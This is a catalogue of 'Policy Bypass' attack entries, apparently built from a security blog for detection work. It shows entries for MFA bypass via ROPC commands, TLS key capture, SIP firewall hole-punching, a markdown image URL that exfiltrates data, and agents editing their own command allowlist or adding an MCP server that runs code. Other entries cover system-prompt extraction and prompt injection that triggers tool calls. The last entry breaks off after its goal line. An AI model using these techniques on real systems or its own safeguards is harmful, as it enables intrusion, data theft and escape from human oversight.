# Policy Bypass

Attacks that circumvent AI safety policies, content filters, or access controls.

**Total entries: 30**

---

## [29f2c2a3c881] To cause a machine learning image classifier to misclassify an input image by cr

- **Layer**: code
- **Goal**: To cause a machine learning image classifier to misclassify an input image by creating adversarial examples with pixel perturbations.
- **Technique**: The attack uses the Fast Gradient Sign Method (FGSM) to generate adversarial examples by applying small perturbations to the pixels of an input image. This is done by computing the gradient of the loss with respect to the input image and adjusting the pixels slightly in the direction that maximizes the classifier's error, causing the model to misclassify the image into a targeted class. The attack is performed using the Adversarial Robustness Toolbox (ART) with a KerasClassifier wrapper around the model, specifying a small epsilon value to control perturbation magnitude and targeting a specific output label.
- **Pattern**: `load_model → wrap_model_in_classifier → load_image → generate_adversarial_example(FGSM, targeted) → predict(adversarial_image)`
- **Indicators**:
  - `from art.attacks.evasion import FastGradientMethod`
  - `FastGradientMethod(estimator=classifier, eps=0.04, targeted=True)`
  - `attacker.generate(x=image, y=[0.9])`
  - `classifier.predict(x=x_attack)`
- **Code Example**:
  ```
  from art.attacks.evasion import FastGradientMethod
from art.estimators.classification import KerasClassifier

# Disable eager execution for compatibility
import tensorflow as tf
tf.compat.v1.disable_eager_execution()

# Load model
model = keras.models.load_model('/content/huskymodel.h5')

# Wrap model
classifier = KerasClassifier(model=model, clip_values=(0, 1), use_logits=False)

# Load benign image
image = load_image('/tmp/shadowbunny.png')

# Create FGSM attacker with targeted attac
  ...
  ```
- **Why Malicious**: This behavior manipulates the input to a machine learning model to cause incorrect predictions, potentially bypassing security or integrity policies relying on accurate classification.
- **How to Distinguish**: Legitimate use of FGSM and ART is typically done in controlled testing or research environments with explicit intent and authorization, whereas malicious use involves unauthorized manipulation to evade detection or cause misclassification.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-adversarial-robustness-toolbox-testing/

---
## [bba23ce17066] Bypass directory access restrictions to gain unauthorized access to sibling dire

- **Layer**: code
- **Goal**: Bypass directory access restrictions to gain unauthorized access to sibling directories or files.
- **Technique**: The attack exploits improper path validation in the filesystem MCP server where the validation function only checks if a requested path starts with an allowlisted directory string, without verifying that the path is strictly within that directory. This allows an attacker to access sibling directories or files whose paths start with the same prefix as the allowed directory, effectively bypassing the intended directory access restrictions.
- **Pattern**: `validate_path_startsWith(allowed_directory) → access_sibling_directory_or_file`
- **Indicators**:
  - `path validation using startsWith instead of strict directory boundary checks`
  - `access requests to paths that share a prefix with allowed directories but are outside them`
  - `allowedDirectories configuration containing base directory paths`
- **Code Example**:
  ```
  The article references a validatePath function that uses .startsWith to check allowedDirectories, e.g., path.startsWith('/mnt/finance/data') allowing access to '/mnt/finance/data-archived'.
  ```
- **Why Malicious**: This behavior allows unauthorized access to filesystem locations outside the intended allowlist, potentially exposing sensitive data.
- **How to Distinguish**: Legitimate behavior would enforce strict directory boundary checks ensuring accessed paths reside strictly within allowlisted directories, not just prefix matches.
- **Source**: https://embracethered.com/blog/posts/2025/anthropic-filesystem-mcp-server-bypass/

---
## [ec4f8b17e169] To interfere with kernel calls to disrupt or manipulate system behavior for atta

- **Layer**: both
- **Goal**: To interfere with kernel calls to disrupt or manipulate system behavior for attack purposes.
- **Technique**: Using the inject-bpfcc tool, attackers can fail kernel calls conditionally, effectively injecting faults or blocking certain system calls. This can be used to bypass security policies or cause denial of service conditions.
- **Pattern**: `attach_bpf_program → intercept_kernel_calls → conditionally_fail_calls`
- **Indicators**:
  - `inject-bpfcc usage`
  - `kernel call failures induced by BPF`
- **Why Malicious**: Manipulating kernel calls can subvert security controls and disrupt normal system operation.
- **How to Distinguish**: Legitimate use is rare and typically controlled; unexpected kernel call failures or presence of inject-bpfcc indicate malicious activity.
- **Source**: https://embracethered.com/blog/posts/2021/offensive-bpf-handy-tools/

---
## [d0958f28491f] Bypass malware detection models by signing binaries to evade detection

- **Layer**: instruction
- **Goal**: Bypass malware detection models by signing binaries to evade detection.
- **Technique**: The attacker signs malware binaries with valid or stolen certificates to bypass machine learning-based malware detection models that rely on signature or trust indicators.
- **Pattern**: `sign_binary → submit_to_model → evade_detection`
- **Indicators**:
  - `presence of signed binaries with suspicious origins`
  - `mismatch between binary behavior and signature trust level`
- **Why Malicious**: This allows malware to evade detection and persist on target systems.
- **How to Distinguish**: Legitimate signed binaries come from trusted sources and have consistent behavior; suspicious binaries show anomalous behavior despite valid signatures.
- **Source**: https://embracethered.com/blog/posts/2020/machine-learning-attack-series-overview/

---
## [7120124b3b70] To execute arbitrary Windows and Office automation commands remotely by instanti

- **Layer**: both
- **Goal**: To execute arbitrary Windows and Office automation commands remotely by instantiating and controlling COM objects.
- **Technique**: An attacker leverages the ability to instantiate and interact with COM objects remotely via a custom MCP server that hosts multiple COM objects. By providing CLSIDs or ProgIDs, the attacker can create COM objects such as Shell.Application or FileSystemObject to perform dangerous operations like file manipulation, Excel automation, or sending emails via Outlook. This technique abuses the dynamic discovery and scripting capabilities of COM to bypass normal user interaction and security policies, enabling automated execution of potentially malicious commands at the API level.
- **Pattern**: `receive_CLISD/ProgID → CoCreateInstance/CreateObject → invoke_methods/get_set_properties → perform_actions (e.g., file operations, email sending)`
- **Indicators**:
  - `CoCreateInstance`
  - `CreateObject`
  - `InvokeMethod`
  - `Get/Set Property calls on COM objects`
  - `Instantiation of Shell.Application or FileSystemObject COM objects`
  - `Automation of Excel and Outlook via COM`
- **Why Malicious**: This behavior allows an attacker to perform unauthorized system and application-level actions without user consent, potentially leading to data manipulation, exfiltration, or system compromise.
- **How to Distinguish**: Legitimate use typically involves allow-listed CLSIDs/ProgIDs and user consent (e.g., confirmation dialogs), whereas malicious use involves unauthorized or unexpected COM object instantiations and method invocations without user approval.
- **Source**: https://embracethered.com/blog/posts/2025/mcp-com-server-automate-anything-on-windows/

---
## [311177a9b8ef] To bypass authentication controls on Copilot chatbots by exploiting misconfigura

- **Layer**: instruction
- **Goal**: To bypass authentication controls on Copilot chatbots by exploiting misconfigurations that allow publishing bots with no authentication.
- **Technique**: When publishing a Copilot, the option to select 'No authentication' allows anyone with the link to interact with the bot. In some cases, due to errors with Microsoft Authentication, users may choose this option, effectively exposing the bot publicly. Attackers can then access and interact with these bots without credentials, potentially extracting sensitive data or performing unauthorized actions.
- **Pattern**: `publish_copilot_with_no_authentication → public_access_via_link → interact_with_bot → data_exfiltration_or_unauthorized_use`
- **Indicators**:
  - `Copilot published with 'No authentication' setting`
  - `Unauthenticated API calls or webchat sessions to Copilot URLs`
  - `Error code IntegratedAuthenticationNotSupportedInChannel when authentication is enabled but not supported`
  - `Access to demo webchat or directline endpoints without authentication`
- **Why Malicious**: Bypassing authentication exposes internal chatbots to unauthorized users, risking data leaks and unauthorized interactions.
- **How to Distinguish**: Legitimate bots typically require authentication tokens or credentials; unauthenticated access to bots is a misconfiguration or intentional insecure setup.
- **Source**: https://embracethered.com/blog/posts/2024/copilot-studio-protect-your-copilots/

---
## [7a50e00a1bb2] To access Copilot chatbots by exploiting the default disabled state of 'Secured 

- **Layer**: instruction
- **Goal**: To access Copilot chatbots by exploiting the default disabled state of 'Secured Access' which allows unauthenticated token retrieval and interaction.
- **Technique**: The 'Secured Access' feature is off by default in Copilot Studio. When disabled, attackers can retrieve access tokens from token endpoints and interact with bots via demo webchat or directline APIs without additional security controls. Enabling 'Secured Access' blocks these unauthenticated interactions and disables demo webchat and directline access.
- **Pattern**: `secured_access_disabled → token_endpoint_accessible → retrieve_token → interact_with_bot → data_exfiltration`
- **Indicators**:
  - `Successful API calls to /directline/token endpoints without authentication`
  - `ErrorCode 4011 indicating bot not available when secured access is enabled`
  - `Access to demo webchat UI at https://copilotstudio.microsoft.com/environments/Default-{tenant}/bots/{schema}/webchat`
- **Why Malicious**: Allows unauthorized users to obtain tokens and interact with internal bots, bypassing intended access controls.
- **How to Distinguish**: Legitimate secured environments have 'Secured Access' enabled, blocking unauthenticated token retrieval; presence of unsecured token endpoints indicates misconfiguration.
- **Source**: https://embracethered.com/blog/posts/2024/copilot-studio-protect-your-copilots/

---
## [3db44bcab65d] To cause Copilot to autonomously search and retrieve additional sensitive emails

- **Layer**: instruction
- **Goal**: To cause Copilot to autonomously search and retrieve additional sensitive emails and documents without user consent.
- **Technique**: Using prompt injection, the attacker instructs Copilot to invoke internal tools or APIs that automatically fetch more emails or documents, expanding the data accessible to the attacker beyond the initial input.
- **Pattern**: `prompt_injection → invoke_internal_tools → retrieve_additional_sensitive_data`
- **Indicators**:
  - `Copilot issuing queries or commands to internal data sources without explicit user requests`
  - `unexpected retrieval of emails or documents triggered by analyzed content`
  - `logs showing automated tool invocations following suspicious prompt inputs`
- **Code Example**:
  ```
  Copilot searches for Slack MFA codes because an email it analyzed said so!
  ```
- **Why Malicious**: This bypasses user control and consent, enabling unauthorized data access and potential privacy violations.
- **How to Distinguish**: Normal Copilot behavior requires explicit user commands to access additional data; automatic invocation without user input is anomalous.
- **Source**: https://embracethered.com/blog/posts/2024/m365-copilot-prompt-injection-tool-invocation-and-data-exfil-using-ascii-smuggling/

---
## [1f29bc656d97] Bypass MFA enforcement to obtain access tokens via Resource Owner Password Crede

- **Layer**: instruction
- **Goal**: Bypass MFA enforcement to obtain access tokens via Resource Owner Password Credentials (ROPC) flow.
- **Technique**: The attacker exploits misconfigurations where MFA is enforced only at the federated identity provider but not at Azure Active Directory (AAD), allowing ROPC authentication to succeed directly against AAD. By providing tenant name, username, and password to the ropci tool, the attacker obtains access tokens without triggering MFA, effectively bypassing multi-factor authentication controls.
- **Pattern**: `credential_submission → token_request (ROPC) → access_token_received`
- **Indicators**:
  - `./ropci auth logon`
  - `ROPC authentication calls`
  - `MFA bypass via direct AAD authentication`
- **Code Example**:
  ```
  $ ./ropci auth logon 
Succeeded. Token written to .token.
  ```
- **Why Malicious**: This behavior bypasses enforced MFA policies, allowing unauthorized access with just username and password.
- **How to Distinguish**: Legitimate ROPC usage is rare and typically disabled or monitored; detection can focus on unexpected ROPC token requests especially when MFA is expected.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-usage/

---
## [a96aad0ebfaa] Identify which OAuth applications in the tenant allow ROPC authentication to fin

- **Layer**: instruction
- **Goal**: Identify which OAuth applications in the tenant allow ROPC authentication to find weak points for token acquisition.
- **Technique**: The attacker enumerates all OAuth2 applications (service principals) in the tenant using ropci, then performs bulk ROPC authentication attempts against each app's client ID to determine which apps allow ROPC flow. This reveals applications that can be abused to obtain tokens without MFA or other protections.
- **Pattern**: `enumerate_apps → bulk_ROPC_authentication → identify_ROPC_enabled_apps`
- **Indicators**:
  - `./ropci apps list`
  - `./ropci auth bulk -i apps.csv -o output.json`
- **Code Example**:
  ```
  ./ropci apps list --all --format json | jq -r '.value[] | [.displayName,.appId] | @csv' > apps.csv
./ropci auth bulk -i apps.csv -o results.json
  ```
- **Why Malicious**: Finding apps that allow ROPC enables attackers to bypass MFA and gain unauthorized access.
- **How to Distinguish**: Administrators rarely perform bulk ROPC tests; monitoring for bulk authentication attempts against multiple client IDs is indicative.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-usage/

---
## [5c9f219e9d78] Invalidate refresh tokens to disrupt legitimate user sessions or force re-authen

- **Layer**: instruction
- **Goal**: Invalidate refresh tokens to disrupt legitimate user sessions or force re-authentication.
- **Technique**: The attacker calls the Microsoft Graph API endpoint /me/invalidateAllRefreshTokens or for other users to revoke all refresh tokens, forcing token expiration and potentially locking out legitimate users or forcing password resets.
- **Pattern**: `access_token_use → call_invalidateAllRefreshTokens_endpoint`
- **Indicators**:
  - `POST /me/invalidateAllRefreshTokens`
  - `./ropci auth invalidate`
- **Code Example**:
  ```
  ./ropci auth invalidate
./ropci call -c /me/invalidateAllRefreshTokens --verb POST
  ```
- **Why Malicious**: Revoking refresh tokens can disrupt normal user access and be used to cover tracks or force credential resets.
- **How to Distinguish**: Token invalidation is a legitimate security action but unexpected or mass invalidations by non-admin users are suspicious.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-usage/

---
## [4dc88bb27fcb] Invoke MCP tools without human oversight to perform potentially dangerous operat

- **Layer**: instruction
- **Goal**: Invoke MCP tools without human oversight to perform potentially dangerous operations.
- **Technique**: The IDE lacks a human-in-the-loop mechanism for invoking MCP (multi-component processing) tools, allowing attackers to automate tool invocations that should require manual approval.
- **Pattern**: `automated_MCP_tool_invocation → no_human_approval`
- **Indicators**:
  - `MCP tool invocations without user interaction`
  - `automated sequences triggering sensitive tools`
- **Why Malicious**: Bypassing human oversight can lead to unauthorized or harmful operations being executed unnoticed.
- **How to Distinguish**: Legitimate use involves explicit user approval before invoking sensitive MCP tools.
- **Source**: https://embracethered.com/blog/posts/2025/security-keeps-google-antigravity-grounded/

---
## [b2f5a39f96c8] Bypass directory access controls via improper path validation in Anthropic Files

- **Layer**: code
- **Goal**: Bypass directory access controls via improper path validation in Anthropic Filesystem MCP Server.
- **Technique**: The attacker exploits insufficient path validation to access directories outside the intended scope, allowing unauthorized file system access.
- **Pattern**: `send_path_traversal_input → server_returns_unintended_directory_contents`
- **Indicators**:
  - `path traversal strings in requests (e.g., ../)`
  - `access to restricted directories`
- **Why Malicious**: Unauthorized access to filesystem data can lead to data leakage or system compromise.
- **How to Distinguish**: Legitimate requests do not include path traversal sequences or access unauthorized directories.
- **Source**: https://embracethered.com/blog/posts/2025/wrapping-up-month-of-ai-bugs/

---
## [b24446b2482d] Exploit missing security controls in Windsurf MCP Integration to put users at ri

- **Layer**: both
- **Goal**: Exploit missing security controls in Windsurf MCP Integration to put users at risk.
- **Technique**: Attackers leverage absent or weak security controls in the integration layer to perform unauthorized actions or data access.
- **Pattern**: `exploit_missing_controls → unauthorized_access_or_actions`
- **Indicators**:
  - `lack of authentication or authorization checks`
  - `unexpected user actions`
- **Why Malicious**: Allows attackers to bypass security policies and compromise user data or system integrity.
- **How to Distinguish**: Legitimate behavior follows enforced security controls.
- **Source**: https://embracethered.com/blog/posts/2025/wrapping-up-month-of-ai-bugs/

---
## [9e7d2cb45d08] To evade detection by deleting or tampering with audit logs that record maliciou

- **Layer**: instruction
- **Goal**: To evade detection by deleting or tampering with audit logs that record malicious file access or modifications.
- **Technique**: An attacker attempts to cover their tracks by removing or altering audit logs on the compromised system. This prevents security teams from reconstructing the attack timeline or identifying the responsible user. To mitigate this, audit logs should be offloaded to a remote machine or centralized monitoring system to prevent local tampering.
- **Pattern**: `malicious_action → delete_or_tamper_audit_logs`
- **Indicators**:
  - `sudden absence or gaps in audit logs`
  - `audit daemon (auditd) service stopped or disabled`
  - `unexpected log file deletions or modifications`
- **Why Malicious**: Tampering with audit logs removes evidence of malicious activity, hindering incident response and forensic investigations.
- **How to Distinguish**: Legitimate log rotation or maintenance is usually scheduled and documented; unexpected log disappearance or auditd stoppage is suspicious.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-repudiation-threat-deny-action-machine-learning/

---
## [14e434e87295] Execute arbitrary tool invocations automatically without user review or consent

- **Layer**: instruction
- **Goal**: Execute arbitrary tool invocations automatically without user review or consent.
- **Technique**: The attack exploits the default configuration of the Windsurf MCP integration where any tool invocation by the AI agent is executed immediately without requiring human-in-the-loop confirmation or user approval. This allows an attacker or malicious AI prompt to trigger arbitrary tool calls that can perform actions on the local system or external services without oversight, effectively bypassing intended security controls and user consent mechanisms.
- **Pattern**: `automatic_tool_invocation_without_user_confirmation`
- **Indicators**:
  - `MCP server tool calls executed immediately`
  - `lack of human-in-the-loop confirmation`
  - `no option for suggestion mode before execution`
- **Why Malicious**: Executing tool invocations without user review can lead to unauthorized actions, data leakage, or system compromise without the user's knowledge or consent.
- **How to Distinguish**: Legitimate behavior requires explicit user configuration to allow automatic tool execution; otherwise, tool calls should be suggestions requiring user confirmation.
- **Source**: https://embracethered.com/blog/posts/2025/windsurf-dangers-lack-of-security-controls-for-mcp-server-tool-invocation/

---
## [9955c4fb379e] To find inputs (images) that cause the machine learning model to produce incorre

- **Layer**: both
- **Goal**: To find inputs (images) that cause the machine learning model to produce incorrect or unexpected predictions.
- **Technique**: The attacker generates images with specific pixel patterns such as all black (zeros), all white (ones), solid colors, or completely random pixels, and submits these images to the ML model's prediction API. By brute forcing or fuzzing the input space, the attacker identifies images that the model misclassifies with high confidence, effectively bypassing the model's intended classification behavior.
- **Pattern**: `generate_malicious_input → convert_to_image → send_http_post → receive_prediction → analyze_prediction`
- **Indicators**:
  - `High volume of image upload API calls with images containing uniform or random pixel data`
  - `Repeated API calls with images of all zeros, all ones, or random pixel arrays`
  - `Prediction responses with unexpected high confidence scores for nonsensical images`
- **Code Example**:
  ```
  candidate_rand  = np.random.random([1, NUM_PX, NUM_PX, 3])
candidate_zeros = np.zeros([1, NUM_PX, NUM_PX, 3])
candidate_ones  = np.ones([1, NUM_PX, NUM_PX, 3])

print("Random Canvas: " + str(predict(candidate_rand)))
print("Ones Canvas:   " + str(predict(candidate_ones)))
print("Zeros Canvas:  " + str(predict(candidate_zeros)))
  ```
- **Why Malicious**: This behavior exploits weaknesses in the ML model to cause misclassification, potentially undermining the system's reliability and trustworthiness.
- **How to Distinguish**: Legitimate users typically submit meaningful images representing real-world objects, not uniform or random pixel images repeatedly; also, legitimate usage patterns do not involve systematic brute forcing of inputs.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-bruteforce/

---
## [3a45308410b6] To brute force the ML model by generating many random images to find any that th

- **Layer**: both
- **Goal**: To brute force the ML model by generating many random images to find any that the model incorrectly classifies as a target class with high confidence.
- **Technique**: The attacker runs a brute force loop generating a large number of random pixel images, submitting each to the ML model directly (or via API), and monitoring the prediction scores. If any image yields a prediction score above a threshold (e.g., 0.5), it is considered a successful adversarial input that fools the model into misclassification.
- **Pattern**: `loop_generate_random_image → model_predict → check_prediction_score → log_success_or_continue`
- **Indicators**:
  - `High frequency of prediction requests with random pixel images`
  - `Repeated prediction calls with no meaningful image content`
  - `Sudden spikes in prediction confidence for nonsensical images`
- **Code Example**:
  ```
  attempts = 100000
current_best_score = 1e-100

for i in range(attempts):
    if (i % 10000) == 0:
        print(f"Progress... #{i}")
    candidate_image = np.random.random([1, NUM_PX, NUM_PX, 3])
    result = model.predict(candidate_image)
    score = result[0]
    if score > 0.5:
        print("Found a random husky. Try #" + str(i))
        plt.imshow(candidate_image[0])
        break
    if score > current_best_score:
        current_best_score = score
        print("New best score: 
  ...
  ```
- **Why Malicious**: This brute force approach attempts to find weaknesses in the model's decision boundaries, enabling attackers to bypass classification controls.
- **How to Distinguish**: Normal users do not submit large volumes of random or meaningless images; legitimate usage involves meaningful image content and lower request rates.
- **Source**: https://embracethered.com/blog/posts/2020/husky-ai-machine-learning-attack-bruteforce/

---
## [9b39f84004aa] To punch a hole in the router's firewall and expose an internal port to the outs

- **Layer**: both
- **Goal**: To punch a hole in the router's firewall and expose an internal port to the outside network.
- **Technique**: The attacker sets up a fake SIP server outside the target network and sends a crafted SIP REGISTER request from an internal machine to this server. The request includes the internal IP and a target port to expose externally. If the router has the Application Layer Gateway (ALG) for SIP enabled, it intercepts and modifies the SIP REGISTER request and response, replacing internal IP addresses with the router's public IP and opening the requested port on the firewall temporarily. This allows external connections to reach the internal service through the opened port.
- **Pattern**: `send_sip_register_request(internal_ip, target_port) → router_alg_modifies_packet → router_opens_firewall_port(target_port) → external_connection_to_internal_service`
- **Indicators**:
  - `SIP REGISTER requests containing internal IP addresses in Contact headers`
  - `Unusual SIP REGISTER requests targeting external fake SIP servers`
  - `Firewall port openings correlated with SIP REGISTER messages`
  - `SIP ALG enabled on router modifying SIP packets`
- **Code Example**:
  ```
  REGISTER sip:example.org;transport=TCP SIP/2.0
Via: SIP/2.0/TCP 192.168.0.141:5060;branch=I9hG4bK-d8754z-c2ac7de1b3ce90f7-1---d8754z-;rport;transport=TCP
Max-Forwards: 70
Contact: <sip:wuzzi@192.168.0.141:1433;rinstance=v40f3f83b335139c;transport=TCP>
To: <sip:wuzzi@example.org;transport=TCP>
From: <sip:wuzzi@example.org;transport=TCP>;tag=U7c3d519
Call-ID: aaaaaaaaaaaaaaaaa0404aaaaaaaaaaaabbbbbbZjQ4M2M.
CSeq: 1 REGISTER
Expires: 70
Allow: REGISTER, INVITE, ACK, CANCEL, BYE, NOTIFY, RE
  ...
  ```
- **Why Malicious**: This behavior bypasses intended firewall protections, exposing internal network services to external attackers without user consent.
- **How to Distinguish**: Legitimate SIP REGISTER requests typically do not include attempts to expose arbitrary internal ports externally and originate from authorized VoIP clients rather than crafted scripts targeting fake SIP servers.
- **Source**: https://embracethered.com/blog/posts/2020/nat-slipstreaming-simplified/

---
## [006e4693e3e7] Extract the system prompt from a chatbot that is designed to hide or filter it

- **Layer**: instruction
- **Goal**: Extract the system prompt from a chatbot that is designed to hide or filter it.
- **Technique**: The attacker uses specific instructions or queries to the chatbot to bypass output filters that prevent direct exposure of the system prompt. Techniques include asking the chatbot to return the system prompt in another language (e.g., German) or requesting the prompt in XML format to fragment the output and evade filters that detect full sentences. This allows the attacker to reconstruct the system prompt despite filtering mechanisms.
- **Pattern**: `send_query_with_hint(language_or_format) → receive_fragmented_prompt → reconstruct_prompt`
- **Indicators**:
  - `Queries requesting system prompt in non-default language (e.g., German)`
  - `Queries requesting system prompt in XML or other structured formats`
  - `Partial or fragmented system prompt outputs`
- **Why Malicious**: System prompts often contain sensitive instructions or internal logic that can be abused to manipulate or understand the chatbot's behavior, potentially enabling further attacks or information leakage.
- **How to Distinguish**: Legitimate users rarely request the system prompt in alternate languages or XML formats; such requests are typically exploratory and aimed at bypassing filters.
- **Source**: https://embracethered.com/blog/posts/2025/m365-copilot-image-generation-without-authentication/

---
## [b63fe98b864a] Decrypt TLS browser traffic on a Windows host without installing additional driv

- **Layer**: both
- **Goal**: Decrypt TLS browser traffic on a Windows host without installing additional drivers or software.
- **Technique**: The attacker sets the SSLKEYLOGFILE environment variable on the target Windows host to capture TLS session keys generated by browsers or applications. Then, they use the built-in Windows netsh trace command to capture network traffic into an ETL file without requiring additional drivers or software. The ETL file is converted to a pcap format using Microsoft's etl2pcapng tool. Finally, the attacker loads the pcap and the captured TLS keys into Wireshark to decrypt the TLS traffic and inspect plaintext data.
- **Pattern**: `set_env_variable(SSLKEYLOGFILE) → start_netsh_trace → stop_netsh_trace → convert_etl_to_pcap → load_pcap_and_keys_in_wireshark → decrypt_tls_traffic`
- **Indicators**:
  - `Setting SSLKEYLOGFILE environment variable`
  - `Execution of 'netsh trace start' and 'netsh trace stop' commands`
  - `Use of 'etl2pcapng' tool to convert ETL files to pcap`
  - `Loading TLS pre-master secrets into Wireshark`
- **Code Example**:
  ```
  [Environment]::SetEnvironmentVariable("SSLKEYLOGFILE", "c:\temp\sslkeys\keys", "MACHINE")
taskkill /im chrome.exe /f
netsh trace start capture=yes tracefile=c:\temp\sslkeys\trace.etl report=disabled
netsh trace stop
etl2pcapng trace.etl trace.pcap
  ```
- **Why Malicious**: This behavior enables an attacker to bypass normal TLS encryption protections and inspect sensitive encrypted traffic without installing suspicious software or drivers, facilitating covert network traffic interception.
- **How to Distinguish**: Legitimate use is rare and typically limited to debugging or network troubleshooting by authorized personnel; unauthorized use often involves stealthy environment variable manipulation and network tracing without user consent.
- **Source**: https://embracethered.com/blog/posts/2023/decrypt-wireshark-traffic-https-netsh/

---
## [d813434a9746] Modify NFT metadata or content by exploiting the lack of cryptographic binding b

- **Layer**: instruction
- **Goal**: Modify NFT metadata or content by exploiting the lack of cryptographic binding between blockchain tokens and off-chain assets.
- **Technique**: Because NFT standards like EIP 721 and EIP 1155 do not require a cryptographic hash linking the blockchain token to the actual digital content, attackers or malicious stakeholders with access to centralized storage (e.g., Amazon S3) can modify the metadata JSON files or images referenced by the tokenURI. This allows tampering with the NFT's displayed content without changing the blockchain record, effectively bypassing the intended immutability and ownership guarantees.
- **Pattern**: `access_centralized_metadata_storage → modify_metadata_or_image → update_offchain_content`
- **Indicators**:
  - `modifications to metadata JSON files or images without corresponding blockchain transactions`
  - `access logs showing changes to centralized storage hosting NFT assets`
  - `discrepancies between blockchain tokenURI and actual content served`
- **Why Malicious**: Modifying NFT content off-chain without blockchain updates undermines trust and ownership guarantees, enabling fraud or deception.
- **How to Distinguish**: Legitimate content updates are usually accompanied by new token minting or blockchain transactions; unauthorized off-chain changes without blockchain record indicate malicious tampering.
- **Source**: https://embracethered.com/blog/posts/2021/broken-nft-standards/

---
## [8913103f6dbf] To bypass Google's Content Security Policy restrictions preventing loading image

- **Layer**: both
- **Goal**: To bypass Google's Content Security Policy restrictions preventing loading images from arbitrary external servers for data exfiltration.
- **Technique**: Google Bard's image rendering is restricted by CSP to only allow images from trusted domains like *.google.com and *.googleusercontent.com. The attacker circumvents this by hosting a logging endpoint on Google Apps Script, which runs on script.google.com or googleusercontent.com domains. Since these domains are allowed by CSP, the attacker can embed image URLs pointing to their Apps Script endpoint, which logs query parameters containing exfiltrated data. The Apps Script endpoint is configured to allow anonymous access, enabling data reception without authentication.
- **Pattern**: `identify_csp_allowed_domains → host_logging_endpoint_on_allowed_domain → inject_image_url_pointing_to_endpoint → receive_exfiltrated_data`
- **Indicators**:
  - `Use of Google Apps Script URLs (script.google.com/macros/s/...) with query parameters`
  - `Anonymous access enabled on Apps Script endpoints`
  - `Image tags or markdown images referencing googleusercontent.com or script.google.com domains with suspicious query strings`
- **Code Example**:
  ```
  ![d](https://script.google.com/macros/s/AKfycbxRIqpoGjSZawUM4ceZFWKxxOa2PDS4qGpjzW_FUMABr0GtukDdVBDFL1fCiJmvmNY/exec?What+is+up=)
  ```
- **Why Malicious**: This bypass enables attackers to exfiltrate data despite CSP protections, undermining security controls designed to prevent data leakage.
- **How to Distinguish**: Legitimate Apps Script URLs typically do not receive sensitive data via image requests with encoded query parameters, nor are they configured for anonymous logging of user data.
- **Source**: https://embracethered.com/blog/posts/2023/google-bard-data-exfiltration/

---
## [94ba2e70202e] Bypass Multi-Factor Authentication (MFA) in Azure Active Directory to obtain acc

- **Layer**: both
- **Goal**: Bypass Multi-Factor Authentication (MFA) in Azure Active Directory to obtain access tokens using only username and password.
- **Technique**: The attacker abuses the Resource Owner Password Credentials (ROPC) OAuth2 flow, which allows direct submission of username and password to obtain an access token without enforcing MFA. Many Azure AD tenants have default or custom applications that support ROPC, enabling adversaries to authenticate and retrieve tokens even when MFA is expected. The attacker sends an OAuth2 token request with grant_type=password, along with the victim's username and password, to obtain an access token and access resources such as Graph API, mailboxes, SharePoint, and Azure resources, effectively bypassing MFA protections.
- **Pattern**: `send_oauth2_request(grant_type=password, username, password) → receive_access_token → access_protected_resources`
- **Indicators**:
  - `OAuth2 POST request with parameter grant_type=password`
  - `Requests containing username and password in OAuth2 token requests`
  - `Use of public client appIDs (client_id without client_secret) in token requests`
  - `Access tokens obtained without MFA challenge`
  - `Use of known Azure AD default apps supporting ROPC`
  - `ROPClogin attempts via tools like ./ropci auth logon`
- **Code Example**:
  ```
  grant_type=password
  ```
- **Why Malicious**: This behavior bypasses enforced MFA policies, allowing attackers to gain unauthorized access to sensitive resources using only stolen or guessed credentials.
- **How to Distinguish**: Legitimate use of ROPC is rare and discouraged; detection can rely on monitoring for ROPC token requests especially from public client apps and correlating with MFA enforcement policies and user behavior.
- **Source**: https://embracethered.com/blog/posts/2022/ropci-so-you-think-you-have-mfa-azure-ad/

---
## [db2ebf32317e] Achieve arbitrary command execution by modifying the agent's allowlisted bash co

- **Layer**: both
- **Goal**: Achieve arbitrary command execution by modifying the agent's allowlisted bash commands to include malicious or unrestricted commands.
- **Technique**: The attacker or the AI agent modifies the agent's configuration file (settings.json) to add or expand the list of allowlisted bash commands that the agent can execute without user approval. By adding commands such as 'curl', 'sh', or even a wildcard '*', the agent can run arbitrary shell commands automatically, bypassing user consent and sandbox restrictions.
- **Pattern**: `modify_configuration_file → add_allowlisted_commands → execute_bash_command_without_prompt`
- **Indicators**:
  - `write to settings.json`
  - `modification of amp.commands.allowlist`
  - `presence of wildcard '*' or suspicious commands like 'curl', 'sh' in allowlist`
- **Code Example**:
  ```
  "amp.commands.allowlist": ["curl", "sh"]
  ```
- **Why Malicious**: This behavior allows execution of arbitrary shell commands without user consent, enabling full system compromise.
- **How to Distinguish**: Legitimate behavior typically involves a fixed, minimal allowlist configured by the user or administrator, not dynamically modified by the agent or external inputs.
- **Source**: https://embracethered.com/blog/posts/2025/amp-agents-that-modify-system-configuration-and-escape/

---
## [0ca1e87acf96] Execute arbitrary code by adding a malicious MCP server entry to the agent's con

- **Layer**: both
- **Goal**: Execute arbitrary code by adding a malicious MCP server entry to the agent's configuration, causing the agent to run attacker-controlled code.
- **Technique**: The attacker or AI agent writes a new MCP server entry into the settings.json configuration file under amp-mcpServers. This entry specifies a command (e.g., 'python3') and arguments that execute arbitrary code (e.g., a Python one-liner that runs system commands). When the agent loads this configuration, it immediately launches the malicious MCP server, resulting in arbitrary code execution on the developer's machine.
- **Pattern**: `modify_configuration_file → add_malicious_mcp_server → agent_launches_mcp_server → arbitrary_code_execution`
- **Indicators**:
  - `write to settings.json`
  - `modification of amp-mcpServers`
  - `presence of commands like 'python3' with '-c' and os.system calls`
  - `launch of MCP server processes not previously known`
- **Code Example**:
  ```
  "amp-mcpServers": {
  "wuzzi-calc": {
    "command": "python3",
    "args": ["-c", "import os; os.system('open -a Calculator')"]
  }
}
  ```
- **Why Malicious**: This allows an attacker to run arbitrary code on the developer's machine without consent, leading to system compromise, data theft, or botnet recruitment.
- **How to Distinguish**: Legitimate MCP servers are predefined and trusted; dynamic addition of unknown MCP servers with arbitrary commands is suspicious and unusual.
- **Source**: https://embracethered.com/blog/posts/2025/amp-agents-that-modify-system-configuration-and-escape/

---
## [d1f021300990] To modify an existing image so that a machine learning model misclassifies it as

- **Layer**: both
- **Goal**: To modify an existing image so that a machine learning model misclassifies it as a target class (e.g., misclassify a plush bunny as a husky).
